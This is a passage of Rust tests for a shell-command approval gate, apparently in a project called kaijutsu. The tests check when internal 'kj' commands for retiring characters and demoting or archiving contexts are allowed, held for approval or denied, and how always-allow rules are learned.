        for source in ["kj character retire ann --confirm", "kj character retire banto --confirm"] {
            let outcome = verdict_of(&d, &ann, source, allow).await;
            assert_eq!(outcome.verdict, GateVerdict::Pending, "{source}: {}", outcome.reason);
            cancel_pending(&d);
        }
        let plain = verdict_of(&d, &ann, "kj character retire plain --confirm", allow).await;
        assert_eq!(plain.verdict, GateVerdict::Allowed, "another character follows the layers: {}", plain.reason);
        let denied = verdict_of(&d, &ann, "kj character retire banto --confirm", "[global]\ndeny = [\"kj character retire\"]\n").await;
        assert_eq!(denied.verdict, GateVerdict::Denied, "{}", denied.reason);
    }

    /// Step `ctx` down the demote ladder until its next step archives it.
    fn demote_until_archiving(d: &crate::kj::KjDispatcher, ctx: kaijutsu_types::ContextId) {
        let db = d.kernel_db.lock();
        while db.get_context(ctx).unwrap().unwrap().demoted_at.is_none() {
            db.demote_context(ctx).unwrap();
        }
    }

    #[tokio::test]
    async fn a_demote_that_archives_a_console_always_asks() {
        let d = gate_dispatcher().await;
        let (ann, con) = always_ask_fixture(&d);
        let allow = "[global]\nallow = [\"kj context demote\"]\n";
        let first = verdict_of(&d, &ann, "kj context demote con", allow).await;
        assert_eq!(first.verdict, GateVerdict::Allowed, "a step that keeps the console live: {}", first.reason);

        let lane = d.kernel_db.lock().find_context_by_label("lane").unwrap().unwrap().context_id;
        demote_until_archiving(&d, con);
        demote_until_archiving(&d, lane);
        let archiving = verdict_of(&d, &ann, "kj context demote con --confirm", allow).await;
        assert_eq!(archiving.verdict, GateVerdict::Pending, "{}", archiving.reason);
        cancel_pending(&d);
        let lane = verdict_of(&d, &ann, "kj context demote lane --confirm", allow).await;
        assert_eq!(lane.verdict, GateVerdict::Allowed, "archiving a lane follows the layers: {}", lane.reason);
        let denied = verdict_of(&d, &ann, "kj context demote con --confirm", "[global]\ndeny = [\"kj context demote\"]\n").await;
        assert_eq!(denied.verdict, GateVerdict::Denied, "{}", denied.reason);
    }

    #[tokio::test]
    async fn no_ask_for_an_act_the_verb_refuses_the_caller() {
        let d = gate_dispatcher().await;
        let (_amy, con) = always_ask_fixture(&d);
        let banto = d.kernel_db.lock().get_character_by_name("banto").unwrap().unwrap().principal_id;
        let mut model = caller_with_context(con);
        model.inv.principal_id = banto;
        model.inv.actor_id = banto;
        demote_until_archiving(&d, con);
        let allow = "[global]\nallow = [\"kj character set\", \"kj character retire\", \"kj context archive\", \
                     \"kj context demote\"]\n";
        for (source, refusal) in [
            ("kj character set ann --no-root --rc actor", "only a live person"),
            ("kj character retire ann", "only a live person"),
            ("kj context archive con", "only ann may"),
            ("kj context demote con", "only ann may"),
        ] {
            let outcome = verdict_of(&d, &model, source, allow).await;
            assert_eq!(outcome.verdict, GateVerdict::Allowed, "{source}: {}", outcome.reason);
            let pending = approval_ledger::ask::list_pending(d.kernel_db.lock().conn_for_ledger()).unwrap();
            assert!(pending.is_empty(), "{source} raised an ask: {pending:?}");
            let argv: Vec<String> = source.split_whitespace().skip(1).map(String::from).collect();
            let mut confirmed = model.clone();
            confirmed.confirmed = true;
            let refused = d.dispatch(&argv, &confirmed).await;
            let crate::kj::KjResult::Err(message) = refused else { panic!("{source}: expected the verb's refusal, got {refused:?}") };
            assert!(message.contains(refusal), "{source}: {message}");
        }
    }

    /// A second person, `bea`, with a root console, and `bea-con`, bea's
    /// console: performed by banto, a child of ann's root console, answering
    /// to bea's. Each context is made a few milliseconds after the one
    /// before, so `fork_children` lists them in the order they were made.
    fn second_person_console(d: &crate::kj::KjDispatcher) -> kaijutsu_types::ContextId {
        let amy_root = crate::kj::test_helpers::register_root_context(d);
        let banto = banto(d);
        let bea = kaijutsu_types::PrincipalId::new();
        std::thread::sleep(std::time::Duration::from_millis(3));
        let bea_root = crate::kj::test_helpers::register_context(d, Some("bea"), None, bea);
        d.kernel_db.lock().insert_character(&crate::kernel_db::CharacterRow {
            rc_dir: Some("person".into()),
            root_ctx: Some(bea_root),
            root: true,
            ..character_row(bea, "bea")
        }).unwrap();
        std::thread::sleep(std::time::Duration::from_millis(3));
        let con = crate::kj::test_helpers::register_context(d, Some("bea-con"), Some(amy_root), banto);
        let db = d.kernel_db.lock();
        db.write_context_character(con, banto, Some(bea_root), None).unwrap();
        db.set_character_console_ctx(bea, Some(con)).unwrap();
        con
    }

    /// The verb's refusal of `source`, run as `caller` with `--confirm`.
    async fn verb_refusal(d: &crate::kj::KjDispatcher, caller: &KjCaller, source: &str) -> String {
        let argv: Vec<String> = source.split_whitespace().skip(1).map(String::from).collect();
        let mut confirmed = caller.clone();
        confirmed.confirmed = true;
        match d.dispatch(&argv, &confirmed).await {
            crate::kj::KjResult::Err(message) => message,
            other => panic!("{source}: expected the verb's refusal, got {other:?}"),
        }
    }

    #[tokio::test]
    async fn no_ask_for_a_retirement_the_verb_refuses_for_another_person_s_console() {
        let d = gate_dispatcher().await;
        let (ann, _con) = always_ask_fixture(&d);
        second_person_console(&d);
        let source = "kj character retire banto";
        let outcome = verdict_of(&d, &ann, source, "[global]\nallow = [\"kj character retire\"]\n").await;
        assert_eq!(outcome.verdict, GateVerdict::Allowed, "{}", outcome.reason);
        let pending = approval_ledger::ask::list_pending(d.kernel_db.lock().conn_for_ledger()).unwrap();
        assert!(pending.is_empty(), "{source} raised an ask: {pending:?}");
        let refusal = verb_refusal(&d, &ann, source).await;
        assert!(refusal.contains("only bea may retire banto"), "{refusal}");
    }

    /// The policy reason `source` asks for, as the RPC ask-tier path
    /// describes it: the shell-gate ask's own description is the statement,
    /// so the console a decision names shows only here.
    fn asking_policy(d: &crate::kj::KjDispatcher, caller: &KjCaller, source: &str, config: &str) -> String {
        let config = crate::kj::gate_policy::GateConfig::parse(config).expect("test config parses");
        let spec = crate::kj::shell_gate::build_shell_gate_spec(source).unwrap();
        let db = d.kernel_db.lock();
        let performer = crate::kj::gate_policy::performer_of(&db, caller.inv.context_id).unwrap();
        let layers = crate::kj::gate_policy::Layers { config: &config, performer: performer.as_ref() };
        let policy = crate::kj::gate_policy::evaluate(&db, &spec, crate::kj::gate_policy::RuleCaller::of(caller), layers).unwrap();
        let planned = kaish_kernel::ast::plan::plan_program(source).unwrap();
        policy.describe_asks_planned(&planned, true).unwrap_or_else(|| panic!("{source} asks for nothing"))
    }

    #[tokio::test]
    async fn an_archive_of_children_asks_only_for_the_consoles_it_reaches() {
        let allow = "[global]\nallow = [\"kj context archive\"]\n";
        let source = "kj context archive --children ann";

        // ann's console `con` is made before bea's: the verb archives con,
        // then refuses at bea-con.
        let d = gate_dispatcher().await;
        let (ann, _con) = always_ask_fixture(&d);
        second_person_console(&d);
        let outcome = verdict_of(&d, &ann, source, allow).await;
        assert_eq!(outcome.verdict, GateVerdict::Pending, "{}", outcome.reason);
        let id = pending_id(&d);
        let description = d.kernel_db.lock().get_approval(&id).unwrap().unwrap().description;
        let policy = asking_policy(&d, &ann, source, allow);
        assert!(description.contains(source), "the description carries the statement: {description}");
        assert!(policy.contains("whose child con ("), "names the console the verb archives: {policy}");
        assert!(!policy.contains("bea-con"), "does not name the one it refuses: {policy}");

        // bea's console is the first child: the verb refuses before it
        // archives anything, so no ask.
        let d = gate_dispatcher().await;
        second_person_console(&d);
        std::thread::sleep(std::time::Duration::from_millis(3));
        let (ann, con) = always_ask_fixture(&d);
        let outcome = verdict_of(&d, &ann, source, allow).await;
        assert_eq!(outcome.verdict, GateVerdict::Allowed, "{}", outcome.reason);
        let pending = approval_ledger::ask::list_pending(d.kernel_db.lock().conn_for_ledger()).unwrap();
        assert!(pending.is_empty(), "{source} raised an ask: {pending:?}");
        let refusal = verb_refusal(&d, &ann, source).await;
        assert!(refusal.contains("only bea may archive it"), "{refusal}");
        assert!(!d.kernel_db.lock().get_context(con).unwrap().unwrap().is_archived(), "the verb archived no console");
    }

    /// Settle every pending ask, so the next submission raises its own.
    fn cancel_pending(d: &crate::kj::KjDispatcher) {
        let db = d.kernel_db.lock();
        let conn = db.conn_for_ledger();
        for row in approval_ledger::ask::list_pending(conn).unwrap() {
            approval_ledger::decide::abandon(conn, &row.request_id, Some("test: the next case raises its own")).unwrap();
        }
    }

    fn seed_family_allow(db: &Arc<parking_lot::Mutex<KernelDb>>, keys: &[&str]) {
        let request_id = seed_allow_rule(db, "family-fixture-digest", "(family fixture)");
        let db = db.lock();
        let conn = db.conn_for_ledger();
        approval_ledger::rules::learn_family_from_approval(
            conn, &request_id, keys, approval_ledger::types::RuleScope::Always, true, Some(&[1, 2, 3]),
        ).unwrap();
    }

    /// A file that does not load is a fault, not a decision: the gate is
    /// unavailable, nothing runs, and the reason names the remedy.
    #[tokio::test]
    async fn an_unusable_gate_toml_makes_the_gate_unavailable() {
        let d = gate_dispatcher().await;
        let caller = registered_caller(&d);
        let spec = crate::kj::shell_gate::build_shell_gate_spec("kj block list").unwrap();
        let config: crate::kj::gate_policy::GateConfigLoad =
            Err(crate::kj::gate_policy::GateConfigError::Parse("line 3: bad".into()));
        let outcome =
            run_gate(d.kernel(), &caller, spec, d.kernel.ledger_flows(), &config).await;
        assert_eq!(outcome.verdict, GateVerdict::Unavailable, "{}", outcome.reason);
        assert!(outcome.ask.is_none(), "no row for a fault");
        assert!(
            outcome.reason.contains("gate.toml") && outcome.reason.contains("kj config reset"),
            "{}",
            outcome.reason
        );
    }

    /// Learn an always-allow rule for `digest` from a fixture ask, and return
    /// the ask's id.
    fn seed_allow_rule(db: &Arc<parking_lot::Mutex<KernelDb>>, digest: &str, label: &str) -> String {
        let seed = approval_ledger::types::NewAsk {
            context_id: vec![],
            actor_id: vec![9, 9, 9],
            reviewer_id: vec![1, 2, 3],
            principal_id: vec![],
            origin: Origin::ShellGate,
            instance: Some("builtin.shell_write".into()),
            tool: Some("shell_write".into()),
            hook_id: None,
            description: "test fixture: seed an allow rule".into(),
            statements: vec![approval_ledger::types::NewPlanStatement {
                statement_digest: digest.to_string(),
                rendered: "(fixture statement)".into(),
                statement_kind: "command".into(),
                commands: vec![NewPlanCommand {
                    name: "seed".into(),
                    args: vec![],
                    redirects: vec![],
                    backgrounded: false,
                }],
                vars: vec![],
            }],
            authorized_label: Some(label.to_string()),
            rc_run_id: None,
            expires_at: None,
            options: vec![],
            signals: vec![],
            cwd: None,
            exec_source: None,
            exec_stdin: None,
        continuation_epoch: None,
            env: vec![],
        };
        let db = db.lock();
        let conn = db.conn_for_ledger();
        let request_id = approval_ledger::ask::create_ask(conn, &seed).unwrap();
        approval_ledger::decide::decide(
            conn,
            &request_id,
            approval_ledger::decide::DecideInput {
                allow: true,
                decided_by: Some(approval_ledger::decide::Answerer {
                    principal: &[1, 2, 3],
                    context: Some(&[4, 5, 6]),
                }),
                decided_option: Some("allow_always"),
                remember_scope: None,
                auto_reason: None,
            },
        )
        .unwrap();
        approval_ledger::rules::learn_from_approval(
            conn,
            &request_id,
            0,
            approval_ledger::types::RuleScope::Always,
            true,
            Some(&[1, 2, 3]),
        )
        .unwrap();
        request_id
    }
}
